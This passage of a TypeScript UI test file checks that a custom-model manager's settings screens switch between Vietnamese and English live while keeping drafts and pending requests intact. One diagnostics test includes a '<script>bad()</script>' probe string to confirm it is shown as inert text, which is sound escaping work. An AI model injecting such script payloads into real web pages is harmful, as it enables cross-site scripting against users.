      externalModelName: 'gpt-second',
      reasoningEffort: 'low',
      supportedReasoningEfforts: ['low', 'high'],
    };
    const f = await fixture(
      '<section id="settings"><h2>Models &amp; Usage</h2></section>',
      [literalDefaultModel, secondModel],
      undefined,
      ({ dom }) => {
        dom.window.document.documentElement.lang = 'vi';
      },
    );

    expect(f.document.querySelector('#agy-custom-models-section h2')?.textContent).toBe('Mô hình tùy chỉnh');
    expect(f.document.getElementById('agy-add-model')?.textContent).toBe('Thêm mô hình');
    expect(f.document.querySelector('label[for="agy-model-search"] span')?.textContent).toBe('Tìm mô hình');

    const content = f.document.getElementById('agy-custom-models-content')!;
    expect(content.textContent).toContain('2/2 đang bật');

    const rowOne = content.querySelector<HTMLElement>('[data-model-name="models/literal-default"]')!;
    expect(rowOne.querySelector('[data-custgrav-role="effort-pill"]')?.textContent).toBe('Mức suy luận: Cao');
    const rowOneDelete = rowOne.querySelector<HTMLButtonElement>('[data-custgrav-action="delete-model"]');
    expect(rowOneDelete?.textContent).toBe('Xóa');

    // Picker + literal model named "Default" + single effort pill sync + raw IPC error preservation
    const menu = f.document.createElement('div');
    menu.setAttribute('role', 'menu');
    menu.setAttribute('data-state', 'open');
    menu.innerHTML =
      '<div>Mô hình</div><div role="menuitem" data-model="models/literal-default"><span>Default</span></div><button role="menuitem">Xem mức sử dụng</button>';
    f.document.body.append(menu);
    await vi.waitFor(() => {
      expect(menu.querySelector<HTMLInputElement>('.agy-model-search-input')?.placeholder).toBe('Tìm mô hình…');
      expect(menu.querySelector('.agy-reasoning-value')?.textContent).toBe('Cao');
    });

    menu.querySelector<HTMLElement>('.agy-reasoning-trigger')!.click();
    await settle();
    const panel = f.document.querySelector<HTMLElement>('.agy-reasoning-panel')!;
    expect(panel.querySelector('.agy-reasoning-header')?.textContent).toContain('Mức độ suy luận');
    expect(panel.querySelector('[data-effort=""]')?.textContent).toContain('Mặc định (Cao)');
    expect(panel.querySelector('[data-effort="xhigh"]')?.textContent).toContain('Rất cao');
    panel.querySelector<HTMLButtonElement>('[data-effort="xhigh"]')!.click();
    await settle();

    expect(rowOne.querySelectorAll('[data-custgrav-role="effort-pill"]')).toHaveLength(1);
    expect(rowOne.querySelector('[data-custgrav-role="effort-pill"]')?.textContent).toBe('Mức suy luận: Rất cao');
    expect(f.getModels()[0].reasoningEffort).toBe('xhigh');
    expect(f.getModels()[0].name).toBe('models/literal-default');

    // Raw IPC error text must remain untouched
    f.handlers['storage:set-model-reasoning-effort'] = () => ({ success: false, error: 'Invalid model' });
    menu.querySelector<HTMLElement>('.agy-reasoning-trigger')!.click();
    await settle();
    const errPanel = f.document.querySelector<HTMLElement>('.agy-reasoning-panel')!;
    errPanel.querySelector<HTMLButtonElement>('[data-effort="low"]')!.click();
    await settle();
    expect(errPanel.querySelector('.agy-reasoning-error')?.textContent).toBe('Invalid model');
    menu.remove();
    errPanel.remove();

    // Delete focus recovery via data-custgrav-action="delete-model" in Vietnamese
    rowOneDelete!.click();
    await settle();
    const delDialog = f.document.querySelector<HTMLElement>('[role="dialog"]')!;
    expect(f.document.getElementById('agy-modal-title')?.textContent).toBe('Xóa mô hình');
    await f.click('Xóa mô hình', delDialog);
    const remainingDelete = content.querySelector<HTMLButtonElement>(
      '[data-model-name="models/second"] button[data-custgrav-action="delete-model"]',
    )!;
    expect(remainingDelete.textContent).toBe('Xóa');
    expect(f.document.activeElement).toBe(remainingDelete);

    // Edit modal + Discovery + live en <-> vi switch preserves modal DOM, draft input, discovery rows, zero IPC
    await f.click('Sửa', content);
    const editModal = f.document.getElementById('agy-modal-card')!;
    expect(Array.from(editModal.querySelectorAll('[role="tab"]')).map((n) => n.textContent)).toEqual([
      'Cơ bản',
      'Định tuyến & giới hạn',
      'Nâng cao',
    ]);
    const modelIdInput = f.input('agy-model-id', 'unsaved-draft-id');
    await f.click('Tải danh sách mô hình', editModal);
    expect(f.document.getElementById('agy-discovery-panel')?.textContent).toContain('model-b');

    const langSelect = f.document.getElementById('agy-ui-language') as HTMLSelectElement;
    const ipcBefore = f.invoke.mock.calls.length;
    langSelect.value = 'en';
    langSelect.dispatchEvent(new f.dom.window.Event('change', { bubbles: true }));
    await settle();

    expect(f.invoke.mock.calls.length).toBe(ipcBefore);
    expect(f.document.getElementById('agy-modal-card')).toBe(editModal);
    expect(Array.from(editModal.querySelectorAll('[role="tab"]')).map((n) => n.textContent)).toEqual([
      'Basics',
      'Routing & limits',
      'Advanced',
    ]);
    expect(modelIdInput.value).toBe('unsaved-draft-id');
    expect(f.document.getElementById('agy-discovery-panel')?.textContent).toContain('model-b');
    await f.click('Close', editModal);

    // Diagnostics & Gateway
    langSelect.value = 'vi';
    langSelect.dispatchEvent(new f.dom.window.Event('change', { bubbles: true }));
    await settle();

    await f.click('Chẩn đoán');
    const diagModal = f.document.getElementById('agy-modal-card')!;
    expect(f.document.getElementById('agy-modal-title')?.textContent).toBe('Chẩn đoán proxy');
    expect(diagModal.textContent).toContain('Hoàn tất');
    expect(diagModal.textContent).toContain('<script>bad()</script>');
    expect(diagModal.textContent).toContain('12 ms');
    await f.click('Đóng', diagModal);

    await f.click('Gateway từ xa');
    const gwModal = f.document.getElementById('agy-modal-card')!;
    expect(f.document.getElementById('agy-modal-title')?.textContent).toBe('Gateway từ xa');
    const gwUrl = f.input('agy-gateway-url', 'https://draft-gw.example');
    langSelect.value = 'en';
    langSelect.dispatchEvent(new f.dom.window.Event('change', { bubbles: true }));
    await settle();
    expect(f.document.getElementById('agy-modal-title')?.textContent).toBe('Remote gateway');
    expect(gwUrl.value).toBe('https://draft-gw.example');
    await f.click('Close', gwModal);
  });

  it('localizes Roles & Swarm across all 4 tabs and preserves raw JSON preview plus mid-flight save state', async () => {
    const models = [
      {
        ...model,
        name: 'models/alpha',
        displayName: 'Alpha',
        nativeModelId: 'MODEL_ALPHA',
        nativeCatalogId: 'alpha-catalog',
      },
      {
        ...model,
        name: 'models/beta',
        displayName: 'Beta',
        nativeModelId: 'MODEL_BETA',
        nativeCatalogId: 'beta-catalog',
      },
    ];
    let resolveSave!: (value: unknown) => void;
    let saveCalls = 0;
    const baseDefaults = {
      schemaVersion: 1,
      fallbackSynthesis: 'auto',
      mode: 'merge',
      customPlacement: 'append',
      filterByUpstreamCatalog: true,
      roleIdMode: 'exact',
    };

    const f = await fixture(
      '<section id="settings"><h2>Models &amp; Usage</h2></section>',
      models,
      undefined,
      ({ dom, setHandler }) => {
        dom.window.document.documentElement.lang = 'vi';
        setHandler('storage:get-orchestrator-roles-config', () => ({
          config: structuredClone(baseDefaults),
          defaults: structuredClone(baseDefaults),
          effectiveRoles: { orchestrators: [], executors: [] },
          effectiveSwarm: {
            mode: 'off',
            defaultWorkerStatus: 'inherit',
            suggestedModels: [],
            suggestedCatalogIds: [],
            unavailableModels: [],
          },
          configSource: 'file',
          revision: 'rev-1',
        }));
        setHandler('storage:save-orchestrator-roles-config', () => {
          saveCalls++;
          return new Promise((resolve) => {
            resolveSave = resolve;
          });
        });
      },
    );

    await f.click('Vai trò & Swarm');
    const modal = f.document.getElementById('agy-modal-card')!;
    expect(Array.from(modal.querySelectorAll('[role="tab"]')).map((n) => n.textContent)).toEqual([
      'Mô hình',
      'Swarm',
      'Nâng cao',
      'Xem trước',
    ]);
    expect(f.document.getElementById('agy-roles-models-counters')?.textContent).toContain('Đang hiện 2/2');

    await f.click('Swarm', modal);
    const swarmModeGroup = f.document.getElementById('agy-orch-swarm-mode')!;
    expect(Array.from(swarmModeGroup.querySelectorAll('button')).map((b) => b.textContent)).toEqual([
      'Tắt',
      'Mô hình đã chọn',
      'Tất cả đang bật',
    ]);
    await f.click('Tất cả đang bật', swarmModeGroup);

    await f.click('Xem trước', modal);
    const statValues = () =>
      Array.from(modal.querySelectorAll('.agy-preview-cards .agy-stat-value')).map((el) => el.textContent);
    expect(statValues()).toEqual(['Nháp (chưa lưu)', 'Tất cả', 'Kế thừa', '4 / 2 · 2']);
    const previewJson = f.document.getElementById('agy-orch-preview')?.textContent || '';
    expect(previewJson).toContain('"mode": "all"');
    expect(previewJson).toContain('"previewOrigin": "local-draft"');
    expect(previewJson).toContain('models/alpha');

    // Start Save, then switch language mid-flight before IPC settles
    const saveBtn = Array.from(modal.querySelectorAll<HTMLButtonElement>('button')).find(
      (b) => b.textContent === 'Lưu',
    )!;
    saveBtn.click();
    await settle();
    expect(saveCalls).toBe(1);
    expect(saveBtn.disabled).toBe(true);

    const langSelect = f.document.getElementById('agy-ui-language') as HTMLSelectElement;
    langSelect.value = 'en';
    langSelect.dispatchEvent(new f.dom.window.Event('change', { bubbles: true }));
    await settle();

    expect(f.document.getElementById('agy-modal-card')).toBe(modal);
    expect(saveCalls).toBe(1);
    expect(saveBtn.disabled).toBe(true);
    expect(statValues()).toEqual(['draft (unsaved)', 'all', 'inherit', '4 / 2 · 2']);

    resolveSave({
      success: true,
      config: { ...baseDefaults, includeCustomInSwarmSuggestedModels: true },
      defaults: structuredClone(baseDefaults),
      effectiveRoles: { orchestrators: [], executors: [] },
      effectiveSwarm: {
        mode: 'all',
        defaultWorkerStatus: 'inherit',
        suggestedModels: ['models/alpha', 'models/beta'],
        suggestedCatalogIds: [],
        unavailableModels: [],
      },
      configSource: 'file',
      revision: 'rev-2',
    });
    await settle();
    expect(saveBtn.disabled).toBe(false);
    expect(statValues()).toEqual(['file', 'all', 'inherit', '0 / 0 · 2']);
    expect(modal.querySelector('.agy-modal-status')?.textContent).toContain('Orchestrator roles configuration saved');
  });

  it('localizes Google Fleet and account editors while preserving fleetBusy reconnect state and drafts on locale switch', async () => {
    const models = [
      { ...googlePoolModel('models/g1', 'acc-1'), googlePool: { strategy: 'quota', preferredAccountId: 'acc-1' } },
      googlePoolModel('models/g2', 'acc-2'),
    ];
    let resolveLogin!: (value: unknown) => void;
    let loginCalls = 0;

    const f = await fixture(
      '<section id="settings"><h2>Models &amp; Usage</h2></section>',
      models,
      undefined,
      ({ dom, setHandler }) => {
        dom.window.document.documentElement.lang = 'vi';
        setHandler('storage:google-test-account', () => ({
          success: true,
          quota: {
            buckets: [
              { id: 'gemini', remainingFraction: 0.75, resetTime: new Date(Date.now() + 7_200_000).toISOString() },
            ],
          },
        }));
        setHandler('storage:google-login', () => {
          loginCalls++;
          return new Promise((resolve) => {
            resolveLogin = resolve;
          });
        });
      },
    );

    const fleet = f.document.getElementById('agy-google-account-pool-section')!;
    expect(fleet.textContent).toContain('Đội tài khoản Google · 1 tài khoản');
    expect(fleet.textContent).toContain('2 pool mô hình');
    expect(fleet.textContent).toContain('Ưu tiên');
    expect(fleet.textContent).toContain('Tự động');
    await vi.waitFor(() => expect(fleet.textContent).toContain('Đặt lại sau'));
    expect(f.document.getElementById('agy-fleet-refresh')?.textContent).toBe('Làm mới hạn mức');

    // Start deferred Reconnect, then switch locale while fleetBusy is active
    const memberG1 = Array.from(fleet.querySelectorAll<HTMLElement>('.agy-fleet-pool')).find(
      (el) => el.dataset.modelName === 'models/g1',
    )!;
    const reconnectBtn = Array.from(memberG1.querySelectorAll<HTMLButtonElement>('button')).find(
      (b) => b.textContent === 'Kết nối lại',
    )!;
    reconnectBtn.click();
    await settle();
    expect(loginCalls).toBe(1);
    expect(f.document.querySelector('#agy-modal-card .agy-modal-status')?.textContent).toBe(
      'Đang chờ đăng nhập Google…',
    );

    const langSelect = f.document.getElementById('agy-ui-language') as HTMLSelectElement;
    const getModelsBefore = f.invoke.mock.calls.filter(([ch]) => ch === 'storage:get-custom-models').length;
    langSelect.value = 'en';
    langSelect.dispatchEvent(new f.dom.window.Event('change', { bubbles: true }));
    await settle();

    expect(loginCalls).toBe(1);
    expect(f.invoke.mock.calls.filter(([ch]) => ch === 'storage:get-custom-models').length).toBe(getModelsBefore);
    expect(fleet.textContent).toContain('Google account fleet · 1 account');
    expect(fleet.textContent).toContain('2 model pools');
    expect(f.document.querySelector('#agy-modal-card .agy-modal-status')?.textContent).toBe(
      'Waiting for Google sign-in…',
    );

    resolveLogin({
      success: true,
      account: {
        id: 'pending-account',
        label: 'Work Account',
        clientId: 'desktop.apps.googleusercontent.com',
        refreshToken: '********',
        accessToken: '********',
        expiresAt: 2000000000000,
        authMode: 'antigravity',
      },
    });
    await settle();
    expect(f.invoke).toHaveBeenCalledWith('storage:google-link-account', {
      modelName: 'models/g1',
      accountId: 'pending-account',
      replaceAccountId: 'acc-1',
    });

    // Account edit draft inside Edit modal survives locale toggle without loss
    langSelect.value = 'vi';
    langSelect.dispatchEvent(new f.dom.window.Event('change', { bubbles: true }));
    await settle();

    const g1Row = f.document.querySelector<HTMLElement>('#agy-custom-models-content [data-model-name="models/g1"]')!;
    await f.click('Sửa', g1Row);
    const modal = f.document.getElementById('agy-modal-card')!;
    await f.click('Sửa tài khoản', modal);
    const accLabelInput = f.input('agy-account-label', 'nhap-tai-khoan-draft');

    langSelect.value = 'en';
    langSelect.dispatchEvent(new f.dom.window.Event('change', { bubbles: true }));
    await settle();
    expect(f.document.getElementById('agy-modal-card')).toBe(modal);
    expect(accLabelInput.value).toBe('nhap-tai-khoan-draft');
    expect(modal.textContent).toContain('Account ID');
  });

  it('updates Diagnostics sub-clauses/numbers/timestamps, Fleet grouped bucket aria, Gateway sync notice, and Update manual fallback live across locale switches', async () => {
    const groupedFleetModel = {
      ...googlePoolModel('models/g-group', 'acc-g'),
      googleAccounts: [
        {
          id: 'acc-g',
          email: 'group@example.com',
          label: 'Group Acc',
          authMode: 'antigravity',
          project: 'proj-g',
          cloudCodeEndpoint: 'https://cloudcode-pa.googleapis.com',
          accessToken: '********',
        },
      ],
    };
    const f = await fixture(
      '<section id="settings"><h2>Models &amp; Usage</h2></section>',
      [model, groupedFleetModel],
      undefined,
      ({ dom, setHandler }) => {
        dom.window.document.documentElement.lang = 'vi';
        setHandler('storage:get-diagnostics', () => ({
          success: true,
          active: 0,
          capacity: 200,
          summary: {
            requests: 2,
            succeeded: 2,
            failed: 0,
            cancelled: 0,
            measuredRequests: 2,
            measuredInputRequests: 1,
            measuredOutputRequests: 0,
            measuredCachedRequests: 1,
            measuredCacheCreateRequests: 1,
            cacheUnknownRequests: 1,
            inputTokens: 1500,
            cachedTokens: 400,
            cacheCreateTokens: 25,
          },
          orchestratorRoles: {
            aicodeMendelActive: false,
            aicodeFetchConfigSeen: true,
            seedDrift: true,
            orchestratorCount: 3,
            executorCount: 2,
            counters: {
              cloudCodeMerged: 1,
              aicodeMerged: 4,
              synthesized: 2,
              seedDrift: 1,
              parseWarnings: 0,
              unchanged: 0,
            },
          },
          recentModels: ['models/primary'],
          requests: [
            {
              id: 'diag-live-1',
              timestamp: 1_700_000_000_000,
              model: 'models/primary',
              provider: 'openai',
              outcome: 'succeeded',
              status: 200,
              latencyMs: 120,
              ttftMs: 42,
              stream: true,
              kind: 'tool-test',
              inputTokens: 1500,
              cachedTokens: 400,
              cacheUnknown: true,
              fallbackUsed: true,
              routeReason: 'primary-429',
              cacheCreateTokens: 25,
            },
          ],
        }));
        setHandler('storage:google-test-account', () => ({
          success: true,
          quota: {
            buckets: [{ id: 'daily', groupName: 'Gemini Pro', remainingFraction: 0.5 }],
          },
        }));
        setHandler('storage:check-upstream-update', () => ({
          success: true,
          repo: 'Thanhh2615/CustGrav',
          branch: 'main',
          currentVersion: '2.0.1',
          currentCommit: '0c5a962',
          latestCommit: 'abc1234',
          upToDate: false,
          canAutoUpdate: true,
          updateCommand: 'git pull --ff-only && npm run build && custgrav up',
        }));
        setHandler('storage:apply-upstream-update', () => ({
          success: false,
          updateCommand: 'git pull --ff-only && npm run build && custgrav up',
        }));
        setHandler('storage:sync-gateway-models', () => ({
          success: true,
          status: 'synced',
          added: 1,
          updated: 2,
          removed: 0,
          skippedCollisions: 0,
          count: 3,
          changed: true,
        }));
      },
    );

    const langSelect = f.document.getElementById('agy-ui-language') as HTMLSelectElement;

    // 1. Fleet grouped bucket aria-label updates live
    const fleet = f.document.getElementById('agy-google-account-pool-section')!;
    await vi.waitFor(() => expect(fleet.querySelector('progress')).toBeTruthy());
    expect(fleet.querySelector('progress')!.getAttribute('aria-label')).toContain('Gemini Pro Giới hạn ngày');

    // 2. Gateway auto-sync notice updates live on locale switch
    f.dom.window.dispatchEvent(new f.dom.window.Event('focus'));
    await vi.waitFor(() => {
      expect(f.document.getElementById('agy-apply-notice')?.textContent).toContain('+1 thêm mới, ~2 cập nhật');
    });

    // 3. Update manual fallback reason (without server error string) updates live
    await f.click('Kiểm tra cập nhật');
    await f.click('Cập nhật ngay', f.document.getElementById('agy-update-status')!);
    expect(f.document.getElementById('agy-update-status')!.textContent).toContain(
      'Không thể tự động áp dụng bản cập nhật.',
    );

    // 4. Open Diagnostics in Vietnamese and switch to English IN PLACE without clicking Refresh
    await f.click('Chẩn đoán');
    const summaryEl = f.document.getElementById('agy-diagnostics-summary')!;
    const requestsEl = f.document.getElementById('agy-diagnostics-requests')!;
    expect(summaryEl.textContent).toContain('không rõ');
    expect(summaryEl.textContent).toContain('tạo cache');
    expect(summaryEl.textContent).toContain('cache chưa rõ');
    expect(summaryEl.textContent).toContain('3 orchestrator, 2 executor');
    expect(requestsEl.textContent).toContain('thử công cụ');
    expect(requestsEl.textContent).toContain('Dự phòng (primary-429)');

    langSelect.value = 'en';
    langSelect.dispatchEvent(new f.dom.window.Event('change', { bubbles: true }));
    await settle();

    // Every nested sub-clause, number, and timestamp in Diagnostics + Fleet + ApplyNotice + UpdateBanner must be English now
    expect(summaryEl.textContent).toContain('1,500 input');
    expect(summaryEl.textContent).toContain('unknown output');
    expect(summaryEl.textContent).toContain('25 cache create');
    expect(summaryEl.textContent).toContain('1 unknown cache');
    expect(summaryEl.textContent).toContain(':fetchConfig seen: yes');
    expect(summaryEl.textContent).toContain('seedDrift: detected');
    expect(summaryEl.textContent).toContain('3 orchestrators, 2 executors');
    expect(summaryEl.textContent).not.toContain('không rõ');
    expect(summaryEl.textContent).not.toContain('tạo cache');
    expect(summaryEl.textContent).not.toContain('cache chưa rõ');
    expect(summaryEl.textContent).not.toContain('phát hiện');
    expect(summaryEl.textContent).not.toContain(': có');

    expect(requestsEl.textContent).toContain('tool test');
    expect(requestsEl.textContent).toContain('Fallback (primary-429)');
    expect(requestsEl.textContent).toContain('1,500 input');
    expect(requestsEl.textContent).toContain('25 cache create');
    expect(requestsEl.textContent).not.toContain('thử công cụ');
    expect(requestsEl.textContent).not.toContain('Dự phòng');
    expect(requestsEl.textContent).not.toContain('tạo cache');

    expect(fleet.querySelector('progress')!.getAttribute('aria-label')).toContain('Gemini Pro Daily limit');
    expect(f.document.getElementById('agy-apply-notice')!.textContent).toContain('+1 added, ~2 updated');
    expect(f.document.getElementById('agy-apply-notice')!.textContent).not.toContain('thêm mới');
    expect(f.document.getElementById('agy-update-status')!.textContent).toContain(
      'Could not apply update automatically.',
    );
  });

  it('includes dark mode CSS rule for #agy-custom-models-section select options covering #agy-ui-language', async () => {
    const f = await fixture();
    const styleText = f.document.getElementById('agy-manager-style')?.textContent || '';
    expect(styleText).toMatch(
      /#agy-custom-models-section select option[^}]*background-color:var\(--card,#161618\);color:var\(--foreground,#ededed\)/,
    );
  });

  it('uses translated UiError fallbacks in requireSuccess/assertIpcValue/assertIpcArray for silent failures and empty/null/undefined payloads', async () => {
    let diagRes: unknown = { success: false };
    let modelsRes: unknown = [model];

    const f = await fixture(
      '<section id="settings"><h2>Models &amp; Usage</h2></section>',
      [model],
      undefined,
      ({ dom, setHandler }) => {
        dom.window.document.documentElement.lang = 'vi';
        setHandler('storage:get-custom-models', () => structuredClone(modelsRes));
        setHandler('storage:delete-custom-model', () => ({ success: false }));
        setHandler('storage:get-diagnostics', () => diagRes);
      },
    );

    const langSelect = f.document.getElementById('agy-ui-language') as HTMLSelectElement;

    // 1. Direct requireSuccess with { success: false } (no .error) uses common.operationFailed and updates live
    await f.click('Xóa', f.document.getElementById('agy-custom-models-content')!);
    const delDialog = f.document.querySelector('[role="dialog"]')!;
    await f.click('Xóa mô hình', delDialog);
    expect(delDialog.querySelector('[role="status"]')?.textContent).toBe('Không thể hoàn tất thao tác.');
    langSelect.value = 'en';
    langSelect.dispatchEvent(new f.dom.window.Event('change', { bubbles: true }));
    await settle();
    expect(delDialog.querySelector('[role="status"]')?.textContent).toBe('The operation could not be completed.');
    await f.click('Close', delDialog);

    // 2. Diagnostics assertIpcValue -> requireSuccess on { success: false }, {}, null, undefined
    langSelect.value = 'vi';
    langSelect.dispatchEvent(new f.dom.window.Event('change', { bubbles: true }));
    await settle();
    for (const badDiag of [{ success: false }, {}, null, undefined]) {
      diagRes = badDiag;
      await f.click('Chẩn đoán');
      const diagModal = f.document.getElementById('agy-modal-card')!;
      expect(diagModal.querySelector('.agy-modal-status')?.textContent).toBe('Không thể tải dữ liệu chẩn đoán.');
      langSelect.value = 'en';
      langSelect.dispatchEvent(new f.dom.window.Event('change', { bubbles: true }));
      await settle();
      expect(diagModal.querySelector('.agy-modal-status')?.textContent).toBe('Could not load diagnostics.');
      await f.click('Close', diagModal);
      langSelect.value = 'vi';
      langSelect.dispatchEvent(new f.dom.window.Event('change', { bubbles: true }));
      await settle();
    }

    // 3. assertIpcArray rejects {} in 'vi' with translated fallback and updates live
    modelsRes = {};
    f.input('agy-model-search', 'p').dispatchEvent(new f.dom.window.Event('input', { bubbles: true }));
    await settle();
    const listErr = f.document.getElementById('agy-custom-models-content')!;
    expect(listErr.textContent).toBe('Không thể tải danh sách mô hình tùy chỉnh.');
    langSelect.value = 'en';
    langSelect.dispatchEvent(new f.dom.window.Event('change', { bubbles: true }));
    await settle();
    expect(listErr.textContent).toBe('Could not load custom models.');
  });

  it('updates Test account, Pool status, quotaCache fallback errors, and form validation errors live across locale switches', async () => {
    const gModel = googlePoolModel('models/g-reg', 'acc-reg');
    let quotaRes: unknown = { success: false };

    const f = await fixture(
      '<section id="settings"><h2>Models &amp; Usage</h2></section>',
      [gModel],
      undefined,
      ({ dom, setHandler }) => {
        dom.window.document.documentElement.lang = 'vi';
        setHandler('storage:google-test-account', () => quotaRes);
        setHandler('storage:google-pool-status', () => ({
          success: true,
          accounts: [{ id: 'acc-reg', inFlight: 1, requests: 3, succeeded: 2, quotaExhausted: true }],
        }));
      },
    );

    const langSelect = f.document.getElementById('agy-ui-language') as HTMLSelectElement;
    const fleet = f.document.getElementById('agy-google-account-pool-section')!;

    // 1. quotaCache fallback error when { success: false } has no .error updates live vi <-> en
    await vi.waitFor(() => expect(fleet.textContent).toContain('Không thể kiểm tra hạn mức.'));
    expect(fleet.textContent).not.toContain('The operation could not be completed.');
    langSelect.value = 'en';
    langSelect.dispatchEvent(new f.dom.window.Event('change', { bubbles: true }));
    await settle();
    expect(fleet.textContent).toContain('Could not check quota.');
    langSelect.value = 'vi';
    langSelect.dispatchEvent(new f.dom.window.Event('change', { bubbles: true }));
    await settle();
    expect(fleet.textContent).toContain('Không thể kiểm tra hạn mức.');

    // 2. Test account summary, Pool status summary, and validation errors update live vi <-> en
    await f.click('Sửa', f.document.getElementById('agy-custom-models-content')!);
    const editModal = f.document.getElementById('agy-modal-card')!;
    quotaRes = {
      success: true,
      quota: {
        email: 'u@example.com',
        planTier: 'Pro',
        buckets: [{ id: 'daily', remainingFraction: 0.5 }, { id: 'weekly' }],
      },
    };
    await f.click('Kiểm tra tài khoản', editModal);
    const accountPanel = f.document.getElementById('agy-google-accounts-list')!.parentElement!;
    const accountStatus = accountPanel.querySelector(':scope > .agy-status')!;
    const editStatus = editModal.querySelector('.agy-modal-status')!;
    expect(accountStatus.textContent).toBe(
      'Đã xác thực tài khoản (u@example.com · Pro). daily: Còn 50%, weekly: chưa rõ phần còn lại. Chưa kiểm tra sinh chữ.',
    );
    langSelect.value = 'en';
    langSelect.dispatchEvent(new f.dom.window.Event('change', { bubbles: true }));
    await settle();
    expect(accountStatus.textContent).toBe(
      'Account verified (u@example.com · Pro). daily: 50% remaining, weekly: remaining unknown. Generation was not tested.',
    );

    await f.click('Pool status', editModal);
    expect(accountStatus.textContent).toBe(
      'Google pool status (1 account):\nacc-reg: ready · 1 in flight · 2/3 ok · quota exhausted',
    );
    langSelect.value = 'vi';
    langSelect.dispatchEvent(new f.dom.window.Event('change', { bubbles: true }));
    await settle();
    expect(accountStatus.textContent).toBe(
      'Trạng thái pool Google (1 tài khoản):\nacc-reg: sẵn sàng · 1 đang chạy · 2/3 thành công · hết hạn mức',
    );

    f.input('agy-api-url', 'not-a-valid-url');
    await f.click('Lưu mô hình', editModal);
    expect(editStatus.textContent).toBe('Nhập đầy đủ URL API bắt đầu bằng http:// hoặc https://.');
    langSelect.value = 'en';
    langSelect.dispatchEvent(new f.dom.window.Event('change', { bubbles: true }));
    await settle();
    expect(editStatus.textContent).toBe('Enter a complete http:// or https:// API URL.');
  });

  it('keeps #agy-ui-language enabled when fleetBusy === true during deferred Fleet login and emits zero cancel IPCs on switch', async () => {
    const gModel = googlePoolModel('models/g-busy', 'acc-busy');
    let resolveLogin!: (value: unknown) => void;

    const f = await fixture(
      '<section id="settings"><h2>Models &amp; Usage</h2></section>',
      [gModel],
      undefined,
      ({ dom, setHandler }) => {
        dom.window.document.documentElement.lang = 'vi';
        setHandler('storage:google-test-account', () => ({ success: true, quota: { buckets: [] } }));
        setHandler('storage:google-login', () => new Promise((resolve) => (resolveLogin = resolve)));
      },
    );

    const langSelect = f.document.getElementById('agy-ui-language') as HTMLSelectElement;
    const fleet = f.document.getElementById('agy-google-account-pool-section')!;
    const memberG1 = fleet.querySelector<HTMLElement>('.agy-fleet-pool')!;
    await f.click('Kết nối lại', memberG1);

    expect(langSelect.disabled).toBe(false);
    langSelect.value = 'en';
    langSelect.dispatchEvent(new f.dom.window.Event('change', { bubbles: true }));
    await settle();

    expect(langSelect.disabled).toBe(false);
    expect(f.document.querySelector('#agy-modal-card .agy-modal-status')?.textContent).toBe(
      'Waiting for Google sign-in…',
    );
    expect(f.invoke.mock.calls.filter(([ch]) => ch === 'storage:google-login-cancel')).toHaveLength(0);

    resolveLogin({ success: false, error: 'Login aborted' });
    await settle();
  });

  it('preserves Roles & Swarm per-model save order, updates partial-save errors without hybrid text, and keeps modal tab/focus/selection across locale switches', async () => {
    const models = [
      {
        ...model,
        name: 'models/a',
        displayName: 'Alpha',
        nativeModelId: 'MODEL_A',
        nativeCatalogId: 'alpha-cat',
        nativeRoles: ['orchestrator'],
      },
      {
        ...model,
        name: 'models/b',
        displayName: 'Beta',
        nativeModelId: 'MODEL_B',
        nativeCatalogId: 'beta-cat',
      },
    ];
    const baseDefaults = {
      schemaVersion: 1,
      fallbackSynthesis: 'auto',
      mode: 'merge',
      customPlacement: 'append',
      filterByUpstreamCatalog: true,
      roleIdMode: 'exact',
    };
    const ipcLog: string[] = [];
    let releaseRoleB!: (value: unknown) => void;
    let releaseConfigSave!: (value: unknown) => void;
    let saveConfigMode: 'defer' | 'silent-fail' = 'defer';

    const f = await fixture(
      '<section id="settings"><h2>Models &amp; Usage</h2></section>',
      models,
      undefined,
      ({ dom, setHandler }) => {
        dom.window.document.documentElement.lang = 'vi';
        setHandler('storage:get-orchestrator-roles-config', () => ({
          config: structuredClone(baseDefaults),
          defaults: structuredClone(baseDefaults),
          effectiveRoles: { orchestrators: ['alpha-cat'], executors: [] },
          configSource: 'file',
          revision: 'rev-1',
        }));
        setHandler('storage:save-custom-model', (payload) => {
          const req = payload as { action?: string; name?: string; nativeRoles?: string[] };
          if (req.action === 'set-native-roles') {
            ipcLog.push(`setNativeRoles:${req.name}`);
            if (req.name === 'models/b') {
              return new Promise((resolve) => {
                releaseRoleB = resolve;
              });
            }
          }
          return { success: true };
        });
        setHandler('storage:save-orchestrator-roles-config', () => {
          ipcLog.push('saveOrchestratorRolesConfig');
          if (saveConfigMode === 'silent-fail') return { success: false };
          return new Promise((resolve) => {
            releaseConfigSave = resolve;
          });
        });
      },
    );

    const langSelect = f.document.getElementById('agy-ui-language') as HTMLSelectElement;

    // 1. Open Roles & Swarm, switch to Preview first to verify JSON invariant across locale switches
    await f.click('Vai trò & Swarm');
    const rolesModal = f.document.getElementById('agy-modal-card')!;
    await f.click('Xem trước', rolesModal);
    const previewBefore = f.document.getElementById('agy-orch-preview')!.textContent;
    langSelect.value = 'en';
    langSelect.dispatchEvent(new f.dom.window.Event('change', { bubbles: true }));
    await settle();
    expect(f.document.getElementById('agy-orch-preview')!.textContent).toBe(previewBefore);
    langSelect.value = 'vi';
    langSelect.dispatchEvent(new f.dom.window.Event('change', { bubbles: true }));
    await settle();
    expect(f.document.getElementById('agy-orch-preview')!.textContent).toBe(previewBefore);

    // 2. Toggle per-model roles and test deferred setNativeRoles -> saveOrchestratorRolesConfig across locale switches
    await f.click('Mô hình', rolesModal);
    const alphaOrch = rolesModal.querySelector<HTMLButtonElement>(
      '[data-model-name="models/a"] button[data-role-action="orchestrator"]',
    )!;
    const betaExec = rolesModal.querySelector<HTMLButtonElement>(
      '[data-model-name="models/b"] button[data-role-action="executor"]',
    )!;
    alphaOrch.click();
    betaExec.click();
    await settle();

    await f.click('Lưu', rolesModal);
    expect(ipcLog).toEqual(['setNativeRoles:models/a', 'setNativeRoles:models/b']);

    // Switch locale while models/b setNativeRoles is pending
    langSelect.value = 'en';
    langSelect.dispatchEvent(new f.dom.window.Event('change', { bubbles: true }));
    await settle();
    expect(f.document.getElementById('agy-modal-card')).toBe(rolesModal);

    releaseRoleB({ success: true });
    await settle();
    expect(ipcLog).toEqual(['setNativeRoles:models/a', 'setNativeRoles:models/b', 'saveOrchestratorRolesConfig']);

    // Switch locale back while saveOrchestratorRolesConfig is pending
    langSelect.value = 'vi';
    langSelect.dispatchEvent(new f.dom.window.Event('change', { bubbles: true }));
    await settle();

    releaseConfigSave({
      success: true,
